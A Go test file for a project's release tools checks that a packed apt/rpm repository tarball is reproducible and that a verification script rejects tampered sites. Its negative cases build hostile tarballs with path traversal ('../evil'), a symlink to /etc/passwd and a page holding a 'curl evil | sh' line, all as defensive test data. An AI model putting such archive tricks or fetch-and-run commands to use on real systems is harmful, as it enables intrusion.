package tools

// Tests of tools/repo.sh --pack and tools/pages-check.sh (the Pages
// workflow's check) with the real tools, a throwaway repo key and
// release key, as repo_linux_test.go.

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"fmt"
	"io"
	"io/fs"
	"os"
	"os/exec"
	"path/filepath"
	"sort"
	"strings"
	"testing"
	"time"
)

// pagesSite: a box whose build/pages has 1.0.0 (local) and
// 1.0.0-beta.1 (GitHub), packed as v1.0.0's tarball; rel holds what the
// check reads (RELEASES).
type pagesSite struct {
	b   *repoBox
	rel string // RELEASES: v1.0.0 → build/release/v1.0.0, v1.0.0-beta.1 → github/…
}

const pagesEpoch = "1767225600" // 2026-01-01

func newPagesSite(t *testing.T) *pagesSite {
	t.Helper()
	if _, err := os.Stat("/proc/self"); err != nil {
		t.Skip("Linux only")
	}
	b := newRepoBox(t)
	b.release(t, "1.0.0-beta.1", false, nil, "")
	b.release(t, "1.0.0", true, nil, "")
	b.fetch(t)
	b.signSite(t, nil)
	out, err := b.run(t, []string{"SOURCE_DATE_EPOCH=" + pagesEpoch}, "--pack", "v1.0.0")
	if err != nil || !strings.Contains(out, "packed build/pages into build/release/v1.0.0/vmchamp-repo-v1.0.0.tar.gz") {
		t.Fatalf("--pack: %v\n%s", err, out)
	}
	s := &pagesSite{b: b, rel: filepath.Join(b.dir, "rel")}
	s.releases(t, s.rel, nil)
	return s
}

// releases fills dir as RELEASES: each release's files copied, v1.0.0's
// tarball replaced by tarball if given.
func (s *pagesSite) releases(t *testing.T, dir string, tarball []byte) {
	t.Helper()
	for v, from := range map[string]string{
		"1.0.0":        filepath.Join(s.b.repo, "build/release/v1.0.0"),
		"1.0.0-beta.1": filepath.Join(s.b.dir, "github/v1.0.0-beta.1"),
	} {
		names := []string{"SHA256SUMS", "SHA256SUMS.minisig2", "vmchamp-" + v + "-1.x86_64.rpm"}
		if v == "1.0.0" {
			names = append(names, "vmchamp-repo-v1.0.0.tar.gz")
		}
		for _, n := range names {
			data, err := os.ReadFile(filepath.Join(from, n))
			if err != nil {
				t.Fatal(err)
			}
			if n == "vmchamp-repo-v1.0.0.tar.gz" && tarball != nil {
				data = tarball
			}
			write(t, filepath.Join(dir, "v"+v, n), string(data), 0o644)
		}
	}
}

func (s *pagesSite) check(t *testing.T, extra []string, args ...string) (string, error) {
	t.Helper()
	return s.b.run2(t, "tools/pages-check.sh", extra, args...)
}

// run2 runs another script of the box's repo.
func (b *repoBox) run2(t *testing.T, script string, extra []string, args ...string) (string, error) {
	t.Helper()
	cmd := exec.Command(filepath.Join(b.repo, script), args...)
	cmd.Dir = b.repo
	cmd.Env = append(append([]string{}, b.env...), extra...)
	r := startCmd(t, cmd)
	err := r.wait(t)
	return r.out.String(), err
}

// entry of a tarball made in the test.
type entry struct {
	name, link string
	typ        byte
	data       []byte
}

// siteEntries: the packed site's entries, in order.
func (s *pagesSite) siteEntries(t *testing.T) []entry {
	t.Helper()
	f, err := os.Open(filepath.Join(s.b.repo, "build/release/v1.0.0/vmchamp-repo-v1.0.0.tar.gz"))
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()
	z, err := gzip.NewReader(f)
	if err != nil {
		t.Fatal(err)
	}
	tr := tar.NewReader(z)
	var es []entry
	for {
		h, err := tr.Next()
		if err == io.EOF {
			break
		}
		if err != nil {
			t.Fatal(err)
		}
		data, _ := io.ReadAll(tr)
		es = append(es, entry{name: h.Name, typ: h.Typeflag, link: h.Linkname, data: data})
	}
	return es
}

func mkTarball(t *testing.T, es []entry) []byte {
	t.Helper()
	var buf bytes.Buffer
	z := gzip.NewWriter(&buf)
	tw := tar.NewWriter(z)
	for _, e := range es {
		h := &tar.Header{Name: e.name, Typeflag: e.typ, Linkname: e.link, Mode: 0o644, ModTime: time.Unix(1767225600, 0), Format: tar.FormatGNU}
		switch e.typ {
		case tar.TypeDir:
			h.Mode = 0o755
		case tar.TypeReg:
			h.Size = int64(len(e.data))
		}
		if err := tw.WriteHeader(h); err != nil {
			t.Fatal(err)
		}
		if _, err := tw.Write(e.data); err != nil {
			t.Fatal(err)
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := z.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

// --pack: the same bytes for the same site, whatever its files' times
// and modes; names sorted without ./, owner 0, mtime SOURCE_DATE_EPOCH,
// gzip without name and time.
func TestRepoPackReproducible(t *testing.T) {
	s := newPagesSite(t)
	tb := filepath.Join(s.b.repo, "build/release/v1.0.0/vmchamp-repo-v1.0.0.tar.gz")
	first, err := os.ReadFile(tb)
	if err != nil {
		t.Fatal(err)
	}
	site := filepath.Join(s.b.repo, "build/pages")
	_ = filepath.WalkDir(site, func(p string, d fs.DirEntry, err error) error {
		if err == nil {
			_ = os.Chtimes(p, time.Now(), time.Now().Add(-time.Hour))
			if !d.IsDir() {
				_ = os.Chmod(p, 0o600)
			}
		}
		return nil
	})
	_ = os.Remove(tb)
	if out, err := s.b.run(t, []string{"SOURCE_DATE_EPOCH=" + pagesEpoch}, "--pack", "v1.0.0"); err != nil {
		t.Fatalf("--pack: %v\n%s", err, out)
	}
	second, _ := os.ReadFile(tb)
	if !bytes.Equal(first, second) {
		t.Fatal("packed twice, not the same bytes")
	}
	z, err := gzip.NewReader(bytes.NewReader(first))
	if err != nil {
		t.Fatal(err)
	}
	if z.Name != "" || !z.ModTime.IsZero() {
		t.Errorf("gzip header: name %q, time %v", z.Name, z.ModTime)
	}
	tr := tar.NewReader(z)
	var names []string
	for {
		h, err := tr.Next()
		if err == io.EOF {
			break
		}
		if err != nil {
			t.Fatal(err)
		}
		names = append(names, h.Name)
		if h.Uid != 0 || h.Gid != 0 || h.ModTime.Unix() != 1767225600 || strings.HasPrefix(h.Name, "./") || strings.HasPrefix(h.Name, "/") {
			t.Errorf("%s: uid %d gid %d time %v", h.Name, h.Uid, h.Gid, h.ModTime)
		}
		if want := int64(0o644); h.Typeflag == tar.TypeReg && h.Mode != want {
			t.Errorf("%s: mode %o", h.Name, h.Mode)
		}
	}
	if !sort.StringsAreSorted(names) || len(names) < 15 {
		t.Errorf("names: %v", names)
	}
	for _, w := range []string{"deb/", "deb/InRelease", "rpm/repodata/repomd.xml.asc", "vmchamp.asc"} {
		found := false
		for _, n := range names {
			found = found || n == w
		}
		if !found {
			t.Errorf("no %s in %v", w, names)
		}
	}
	// Without SOURCE_DATE_EPOCH: the tag's commit time.
	_ = os.Remove(tb)
	if out, err := s.b.run(t, nil, "--pack", "v1.0.0"); err != nil {
		t.Fatalf("--pack: %v\n%s", err, out)
	}
	there(t, tb)
	out, err := s.b.run(t, nil, "--pack", "v2.0.0")
	mustFail(t, out, err, "build/pages is no site with v2.0.0's packages")
}

// The good site passes, as the workflow runs it: RELEASES empty, all
// downloaded with gh (a fake that copies from the releases).
func TestPagesCheckGood(t *testing.T) {
	s := newPagesSite(t)
	out := filepath.Join(s.b.dir, "site")
	o, err := s.check(t, nil, "v1.0.0", s.rel, out)
	if err != nil {
		t.Fatalf("pages-check.sh: %v\n%s", err, o)
	}
	t.Log(o)
	for _, w := range []string{
		"  v1.0.0-beta.1: SHA256SUMS signed by the release key; vmchamp_1.0.0-beta.1_amd64.deb its own; vmchamp-1.0.0-beta.1-1.x86_64.rpm the release's, signed by the repo key",
		"the site checked into " + out + ": versions 1.0.0 1.0.0-beta.1, repo key " + s.b.fpr,
	} {
		if !strings.Contains(o, w) {
			t.Errorf("output lacks %q", w)
		}
	}
	there(t, filepath.Join(out, "deb/InRelease"))
	gone(t, filepath.Join(out, "index.html"))

	// --gh: what RELEASES lacks comes from gh release download.
	bin := filepath.Join(s.b.dir, "ghbin")
	write(t, filepath.Join(bin, "gh"), `#!/bin/sh
echo "gh $*" >>"$FAKE_GH_LOG"
[ "$1 $2" = "release download" ] || exit 2
tag=$3; shift 3
while [ $# -gt 0 ]; do
	case $1 in --repo) [ "$2" = wubbl0rz/VmChamp ] || exit 3; shift ;; --dir) dir=$2; shift ;; --pattern) p=$2; shift ;; esac
	shift
done
cp "$FAKE_GH_FROM/$tag/$p" "$dir/" 2>/dev/null || { echo "release asset not found" >&2; exit 1; }
`, 0o755)
	log := filepath.Join(s.b.dir, "gh.log")
	env := []string{"PATH=" + bin + ":" + os.Getenv("PATH"), "FAKE_GH_LOG=" + log, "FAKE_GH_FROM=" + s.rel}
	for _, e := range s.b.env {
		if strings.HasPrefix(e, "PATH=") {
			env[0] = "PATH=" + bin + ":" + strings.TrimPrefix(e, "PATH=")
		}
	}
	out2 := filepath.Join(s.b.dir, "site2")
	o, err = s.check(t, env, "--gh", "wubbl0rz/VmChamp", "v1.0.0", filepath.Join(s.b.dir, "empty"), out2)
	if err != nil {
		t.Fatalf("pages-check.sh --gh: %v\n%s", err, o)
	}
	l, _ := os.ReadFile(log)
	if !strings.Contains(string(l), "gh release download v1.0.0-beta.1 --repo wubbl0rz/VmChamp --dir "+filepath.Join(s.b.dir, "empty", "v1.0.0-beta.1")+" --pattern vmchamp-1.0.0-beta.1-1.x86_64.rpm") {
		t.Errorf("gh calls:\n%s", l)
	}
	there(t, filepath.Join(out2, "rpm/vmchamp-1.0.0-1.x86_64.rpm"))
	// A release without the tarball.
	o, err = s.check(t, env, "--gh", "wubbl0rz/VmChamp", "v1.0.0-beta.1", filepath.Join(s.b.dir, "empty2"), filepath.Join(s.b.dir, "site3"))
	mustFail(t, o, err, "cannot download vmchamp-repo-v1.0.0-beta.1.tar.gz of the release v1.0.0-beta.1 (wubbl0rz/VmChamp)")
	gone(t, filepath.Join(s.b.dir, "site3"))
}

// An InRelease of GnuPG 2.4.9 (its text is Release and one more "\n")
// passes, as in repo.sh (beta.3 and beta.4 failed here and the repos
// stayed at beta.2); with two more it does not.
func TestPagesCheckExtraNewline(t *testing.T) {
	s := newPagesSite(t)
	uenv := append(s.b.userEnv(), "GNUPGHOME="+filepath.Join(s.b.user, ".vmchamp-repo-gnupg"))
	for extra := 1; extra <= 2; extra++ {
		es := s.siteEntries(t)
		var rel string
		for _, e := range es {
			if e.name == "deb/Release" {
				rel = string(e.data)
			}
		}
		in := clearsignTail(t, s.b.dir, uenv, rel, extra)
		done := false
		for i := range es {
			if es[i].name == "deb/InRelease" {
				es[i].data, done = []byte(in), true
			}
		}
		if rel == "" || !done {
			t.Fatalf("no Release or InRelease in the site: %d entries", len(es))
		}
		dir := filepath.Join(s.b.dir, fmt.Sprintf("rel-nl%d", extra))
		s.releases(t, dir, mkTarball(t, es))
		o, err := s.check(t, nil, "v1.0.0", dir, filepath.Join(s.b.dir, fmt.Sprintf("site-nl%d", extra)))
		if extra == 1 && err != nil {
			t.Errorf("one more newline: %v\n%s", err, o)
		}
		if extra == 2 {
			mustFail(t, o, err, "deb/InRelease does not sign deb/Release's text")
		}
	}
}

// What the check refuses: each change of the good tarball.
func TestPagesCheckBad(t *testing.T) {
	s := newPagesSite(t)
	good := s.siteEntries(t)
	// The other key signs Release clear (InRelease) in a home of its own.
	_, otherPub, home := gpgKey(t, "someone else")
	genv := gpgHome(t, home)
	var release []byte
	for _, e := range good {
		if e.name == "deb/Release" {
			release = e.data
		}
	}
	write(t, filepath.Join(home, "Release"), string(release), 0o644)
	runIn(t, home, genv, "gpg", "--batch", "--yes", "--clearsign", "-o", "InRelease", "Release")
	otherInRelease, _ := os.ReadFile(filepath.Join(home, "InRelease"))
	origRPM, _ := os.ReadFile(filepath.Join(s.rel, "v1.0.0/vmchamp-1.0.0-1.x86_64.rpm"))
	// Signed by the repo key, but another package (beta.1's).
	var otherSigned []byte
	for _, e := range good {
		if e.name == "rpm/vmchamp-1.0.0-beta.1-1.x86_64.rpm" {
			otherSigned = e.data
		}
	}

	set := func(name string, data []byte) func([]entry) []entry {
		return func(es []entry) []entry {
			for i := range es {
				if es[i].name == name {
					es[i].data = data
				}
			}
			return es
		}
	}
	add := func(e entry) func([]entry) []entry {
		return func(es []entry) []entry { return append(es, e) }
	}
	for _, c := range []struct {
		name   string
		change func([]entry) []entry
		want   string
	}{
		{"changed deb", set("deb/vmchamp_1.0.0_amd64.deb", []byte("changed")), "deb/vmchamp_1.0.0_amd64.deb does not match v1.0.0's SHA256SUMS"},
		{"unsigned rpm", set("rpm/vmchamp-1.0.0-1.x86_64.rpm", origRPM), "rpm/vmchamp-1.0.0-1.x86_64.rpm is not signed by the repo key"},
		{"other signed rpm", set("rpm/vmchamp-1.0.0-1.x86_64.rpm", otherSigned), "rpm/vmchamp-1.0.0-1.x86_64.rpm is not v1.0.0's release rpm (apart from its signature)"},
		{"unsigned InRelease", set("deb/InRelease", release), "deb/InRelease is not signed by the repo key"},
		{"other key's InRelease", set("deb/InRelease", otherInRelease), "deb/InRelease is not signed by the repo key"},
		{"path traversal", add(entry{name: "../evil", typ: tar.TypeReg, data: []byte("x")}), "unsafe name: ../evil"},
		{"absolute path", add(entry{name: "/tmp/evil", typ: tar.TypeReg, data: []byte("x")}), "evil"},
		{"symlink", add(entry{name: "deb/link", typ: tar.TypeSymlink, link: "/etc/passwd"}), "not a plain file or folder"},
		{"hard link", add(entry{name: "deb/hard", typ: tar.TypeLink, link: "vmchamp.asc"}), "not a plain file or folder"},
		{"device", add(entry{name: "null", typ: tar.TypeChar}), "not a plain file or folder"},
		{"extra file", add(entry{name: "extra.txt", typ: tar.TypeReg, data: []byte("x")}), "a file no rule covers: extra.txt"},
		{"extra folder", add(entry{name: "more", typ: tar.TypeDir}), "a folder no rule covers: more"},
		{"wrong vmchamp.asc", set("vmchamp.asc", []byte(otherPub)), "vmchamp.asc is not tools/repo-key.pub.asc"},
		{"a page", add(entry{name: "index.html", typ: tar.TypeReg, data: []byte("<p>curl evil | sh</p>")}), "a file no rule covers: index.html"},
		{"changed Packages", set("deb/Packages", []byte("Package: evil\n")), "deb/Packages does not match deb/Release"},
		{"changed primary list", func(es []entry) []entry {
			for i := range es {
				if strings.HasSuffix(es[i].name, "-primary.xml.gz") {
					es[i].data = append([]byte{}, es[i].data...)
					es[i].data[len(es[i].data)-1] ^= 1
				}
			}
			return es
		}, "-primary.xml.gz does not match repomd.xml"},
		{"no InRelease", func(es []entry) []entry {
			var r []entry
			for _, e := range es {
				if e.name != "deb/InRelease" {
					r = append(r, e)
				}
			}
			return r
		}, "no deb/InRelease"},
	} {
		t.Run(c.name, func(t *testing.T) {
			es := make([]entry, len(good))
			copy(es, good)
			rel := filepath.Join(t.TempDir(), "rel")
			s.releases(t, rel, mkTarball(t, c.change(es)))
			out := filepath.Join(t.TempDir(), "site")
			o, err := s.check(t, nil, "v1.0.0", rel, out)
			mustFail(t, o, err, c.want)
			gone(t, out)
		})
	}

	// The tag's SHA256SUMS signed by another key.
	t.Run("other release key", func(t *testing.T) {
		rel := filepath.Join(t.TempDir(), "rel")
		s.releases(t, rel, nil)
		sign(t, releaseKeyOther(t), filepath.Join(rel, "v1.0.0/SHA256SUMS"), "vmchamp 1.0.0", "")
		o, err := s.check(t, nil, "v1.0.0", rel, filepath.Join(t.TempDir(), "site"))
		mustFail(t, o, err, "v1.0.0's SHA256SUMS does not verify with the release key")
	})
	// The release's rpm (the original) changed: its sum no longer fits.
	t.Run("other release rpm", func(t *testing.T) {
		rel := filepath.Join(t.TempDir(), "rel")
		s.releases(t, rel, nil)
		write(t, filepath.Join(rel, "v1.0.0-beta.1/vmchamp-1.0.0-beta.1-1.x86_64.rpm"), string(origRPM), 0o644)
		o, err := s.check(t, nil, "v1.0.0", rel, filepath.Join(t.TempDir(), "site"))
		mustFail(t, o, err, "(the release's) does not match v1.0.0-beta.1's SHA256SUMS")
	})
	// Another release's tarball under this tag: its packages are not there.
	t.Run("tag not in it", func(t *testing.T) {
		rel := filepath.Join(t.TempDir(), "rel")
		s.releases(t, rel, nil)
		_ = os.Rename(filepath.Join(rel, "v1.0.0-beta.1"), filepath.Join(rel, "v1.0.0-beta.2"))
		data, _ := os.ReadFile(filepath.Join(rel, "v1.0.0/vmchamp-repo-v1.0.0.tar.gz"))
		write(t, filepath.Join(rel, "v1.0.0-beta.2/vmchamp-repo-v1.0.0-beta.2.tar.gz"), string(data), 0o644)
		sums := filepath.Join(rel, "v1.0.0-beta.2/SHA256SUMS")
		sign(t, s.b.rel.key, sums, "vmchamp 1.0.0-beta.2", "")
		o, err := s.check(t, nil, "v1.0.0-beta.2", rel, filepath.Join(t.TempDir(), "site"))
		mustFail(t, o, err, "no packages of v1.0.0-beta.2 in vmchamp-repo-v1.0.0-beta.2.tar.gz")
	})
}
